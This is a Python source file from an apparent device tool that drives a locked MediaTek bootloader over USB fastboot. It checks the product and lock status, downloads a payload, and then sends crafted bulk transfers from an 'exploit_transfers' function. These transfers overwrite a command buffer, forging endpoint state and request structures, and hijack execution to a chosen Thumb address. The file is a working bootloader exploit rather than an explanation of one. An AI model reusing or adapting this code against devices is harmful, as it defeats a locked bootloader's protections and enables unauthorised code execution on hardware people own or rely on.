from __future__ import annotations

import contextlib
import struct
import time
from typing import TYPE_CHECKING, Any

from firebreak.mediatek.libusb import backend, pyusb
from firebreak.ui import FatalError

if TYPE_CHECKING:
    from collections.abc import Iterator

BULK_OUT_EP = 0x41E45EC8
COMMAND_BUFFER = 0x41E44700
DOWNLOAD_CHUNK = 0x10000
EP_IN = 0x81
EP_OUT = 0x01
FAKE_COUNT = 0x41
FAKE_REQUEST = COMMAND_BUFFER + 0x140
FAKE_STATE = COMMAND_BUFFER + 0x100
FASTBOOT_PRODUCTS = {"crumpet": "OKAYCRUMPET", "doebrite": "OKAYDOEBRITE"}
FRAME = 64
IDLE_LIMIT = 6
INTERFACE = 0
INTERFACE_IDENTITY = (255, 66, 3)
PACKET = 512
PREFIXES = (b"OKAY", b"FAIL", b"DATA", b"INFO")
PRODUCT_PID = 0x0C01
PRODUCT_VID = 0x0BB4
SPLIT = 8
TELEMETRY_WINDOW = 15.0


class Fastboot:
    def __init__(self, *, core: Any, device: Any) -> None:  # ruff: ignore[any-type]
        self.core = core
        self.device = device

    def close(self) -> None:
        with contextlib.suppress(self.core.core.USBError):
            self.core.util.release_interface(self.device, INTERFACE)
        with contextlib.suppress(self.core.core.USBError):
            self.core.util.dispose_resources(self.device)

    def download(self, *, payload: bytes) -> None:
        self.write_exact(data=f"download:{len(payload):08x}".encode("ascii"))
        ready = self.response()
        if ready != f"DATA{len(payload):08x}":
            raise FatalError(message=f"fastboot refused the download: {ready!r}")
        for offset in range(0, len(payload), DOWNLOAD_CHUNK):
            self.write_exact(data=payload[offset : offset + DOWNLOAD_CHUNK])
            time.sleep(0.005)
        if self.response(timeout_ms=5000) != "OKAY":
            raise FatalError(message="the download did not finish")

    def ensure(self, *, board: str, bundle_size: int) -> None:
        product = self.getvar(name="product")
        if product != FASTBOOT_PRODUCTS[board]:
            raise FatalError(
                message=f"fastboot names this {product!r}, not the {board}"
            )
        if self.getvar(name="unlock_status") != "OKAYfalse":
            raise FatalError(message="the bootloader does not report as locked")
        maximum = int(self.getvar(name="max-download-size")[4:], 0)
        if maximum < bundle_size:
            raise FatalError(message="the recovery bundle exceeds the download limit")

    def getvar(self, *, name: str, timeout_ms: int = 1500) -> str:
        self.write_exact(data=f"getvar:{name}".encode("ascii"), timeout_ms=timeout_ms)
        answer = self.response(timeout_ms=timeout_ms)
        if not answer.startswith("OKAY"):
            raise FatalError(message=f"fastboot rejected getvar:{name}: {answer!r}")
        return answer

    def hand_off(self, *, board: str, entry_thumb: int, payload: bytes) -> list[str]:
        self.ensure(board=board, bundle_size=len(payload))
        self.download(payload=payload)
        for transfer in exploit_transfers(entry_thumb=entry_thumb):
            self.write_exact(data=transfer, timeout_ms=2000)
        return self.telemetry()

    def response(self, *, timeout_ms: int = 2500) -> str:
        frames = []
        deadline = time.monotonic() + timeout_ms / 1000
        while time.monotonic() < deadline:
            remaining = max(1, int((deadline - time.monotonic()) * 1000))
            frame = bytes(self.device.read(EP_IN, FRAME, remaining))
            frames.append(frame)
            if frame.startswith(PREFIXES):
                return b"".join(frames).decode("ascii", "backslashreplace")
        raise FatalError(message="fastboot did not answer in time")

    def telemetry(self) -> list[str]:
        frames, idle = [], 0
        deadline = time.monotonic() + TELEMETRY_WINDOW
        while time.monotonic() < deadline and idle < IDLE_LIMIT:
            remaining = max(1, int((deadline - time.monotonic()) * 1000))
            try:
                frame = bytes(self.device.read(EP_IN, PACKET, min(2500, remaining)))
            except self.core.core.USBTimeoutError:
                idle += 1
                continue
            except self.core.core.USBError:
                break
            idle = 0
            frames.append(frame.decode("ascii", "backslashreplace"))
        return frames

    def write_exact(self, *, data: bytes, timeout_ms: int = 5000) -> None:
        accepted = int(self.device.write(EP_OUT, data, timeout_ms))
        if accepted != len(data):
            raise FatalError(message=f"short write: {accepted}/{len(data)}")


def attach() -> Fastboot:
    core = pyusb()
    device = core.core.find(
        backend=backend(), idProduct=PRODUCT_PID, idVendor=PRODUCT_VID
    )
    if device is None:
        raise FatalError(
            message=f"no fastboot device {PRODUCT_VID:04x}:{PRODUCT_PID:04x} answered"
        )
    validate(core=core, device=device)
    core.util.claim_interface(device, INTERFACE)
    return Fastboot(core=core, device=device)


def exploit_transfers(*, entry_thumb: int) -> Iterator[bytes]:
    if not entry_thumb & 1:
        raise FatalError(message="handoff entry must be a Thumb address")
    packets = [bytearray(PACKET) for _ in range(SPLIT + 4)]
    struct.pack_into("<I", packets[0], FAKE_STATE - COMMAND_BUFFER + 0x14, FAKE_COUNT)
    struct.pack_into("<I", packets[0], FAKE_REQUEST - COMMAND_BUFFER + 4, FAKE_COUNT)
    struct.pack_into("<I", packets[0], FAKE_REQUEST - COMMAND_BUFFER + 8, entry_thumb)
    tail = BULK_OUT_EP - (COMMAND_BUFFER + (SPLIT + 3) * PACKET)
    struct.pack_into("<I", packets[-1], tail, FAKE_STATE)
    struct.pack_into("<I", packets[-1], tail + 8, FAKE_REQUEST)
    struct.pack_into("<I", packets[-1], tail + 0x14, 0)
    yield from (bytes(p) for p in packets[:SPLIT])
    yield b"".join(bytes(p) for p in packets[SPLIT:])


def validate(*, core: Any, device: Any) -> None:  # ruff: ignore[any-type]
    interface = device.get_active_configuration()[INTERFACE, 0]
    identity = (
        int(interface.bInterfaceClass),
        int(interface.bInterfaceSubClass),
        int(interface.bInterfaceProtocol),
    )
    if identity != INTERFACE_IDENTITY:
        raise FatalError(message=f"unexpected fastboot interface {identity!r}")
    endpoints = {int(endpoint.bEndpointAddress): endpoint for endpoint in interface}
    for address in (EP_OUT, EP_IN):
        endpoint = endpoints.get(address)
        bulk = endpoint is not None and (
            core.util.endpoint_type(endpoint.bmAttributes)
            == core.util.ENDPOINT_TYPE_BULK
        )
        if not bulk or int(endpoint.wMaxPacketSize) != PACKET:
            raise FatalError(message=f"fastboot bulk endpoint {address:#x} is wrong")
